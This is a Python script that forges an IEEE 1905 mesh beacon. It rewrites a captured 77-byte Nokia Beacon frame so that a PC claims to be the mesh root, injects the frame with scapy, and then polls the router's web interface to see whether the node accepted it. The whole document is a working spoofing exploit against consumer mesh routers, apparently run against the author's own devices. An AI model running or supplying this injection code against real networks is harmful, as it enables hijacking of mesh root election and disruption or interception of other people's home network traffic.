"""PC root-declaration (clean build, exact offsets from the 77-byte capture):
 byte 24..35 : root-claim serial  ALCLB2B28282 -> ALCLB2PC0001   (PC claims root)
 byte 51     : PC table-entry status 00 -> 01                    (detected/online)
 byte 68..73 : MAC field  MAC_21 -> MAC_29 (PC's I219-V)
Sent from Ethernet 4 (src MAC MAC_29) to MAC_03 (1905 mcast).
Watch 193: PC entry state, root_info, entry count."""
import os, sys, time, json
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
np = r"C:\Program Files\Npcap\W64"
if np not in os.environ.get("PATH", ""):
    os.environ["PATH"] = np + ";" + os.environ.get("PATH", "")
from scapy.all import conf, sendp, Ether, Raw
sys.path.insert(0, os.getcwd())
from nokia_beacon2 import Beacon2
P = os.environ.get("NOKIA_PASS","__NOKIA_UI_PASS__")

# 193's exact 77-byte beacon from the capture
b = bytearray(bytes.fromhex(
    "00000004551900c00b0036e030050100"
    "304418a98601030c414c434c4232423238323832"   # +030c ALCLB2B28282
    "010c414c434c4232413535393334"                 # +010c ALCLB2A55934
    "000c414c434c4232504330303031"                 # +000c ALCLB2PC0001
    "00010006b28fa9fa8261000000"))
assert len(b) == 77, len(b)
assert b[24:36] == b"ALCLB2B28282", "root-claim offset wrong"
assert b[53:65] == b"ALCLB2PC0001", "PC entry offset wrong"
b[24:36]  = b"ALCLB2PC0001"      # PC claims root
b[51]     = 0x01                 # PC table entry: status not-detected -> detected
b[68:74]  = bytes.fromhex("e454e86a410e")  # MAC field = PC I219-V
payload = bytes(b)
print("forged 77-byte PC-claim beacon OK")

names = list(conf.ifaces.keys())
pick = next((n for n in names if str(getattr(conf.ifaces[n],"name","")) == "Ethernet 4"), None)
if not pick:
    pick = next((n for n in names if str(getattr(conf.ifaces[n],"ip","")).startswith("192.168.18")), None)
print("iface:", pick, conf.ifaces[pick].name if pick else "?")
if not pick:
    sys.exit(0)
pkt = Ether(dst="MAC_03", src="MAC_29", type=0x893a) / Raw(load=payload)

def q193():
    for _ in range(3):
        n = Beacon2("192.168.8.193", "admin", P)
        try:
            if n.login():
                ms = n.get("mesh_status_web_app.cgi")
                det = ms.get("beacon_detail") or []
                pc = [e for e in det if e.get("SerialNumber") == "ALCLB2PC0001"]
                return pc, ms.get("root_info")
        except Exception:
            time.sleep(3)
    return None, None

changed = False
for rnd in range(10):
    for _ in range(3):
        sendp(pkt, iface=pick)
        time.sleep(1.0)
    time.sleep(2)
    pc, root = q193()
    st = pc[0] if pc else {}
    print("[round %d] PC entry: online=%s %s | root: %s" % (
        rnd, st.get("isOnline"), st.get("OnboardStatus"),
        (root[0].get("OnboardStatus","?") + "/" + root[0].get("RootMacAddress","?") if root else "?")))
    if st.get("isOnline") in ("1", 1) or "MAC_17" not in json.dumps(root or []):
        print("\n>>> 193 REACTED: PC detected or root switched")
        changed = True
        break
    time.sleep(3)
print("REACTED:", changed)
print("DONE")


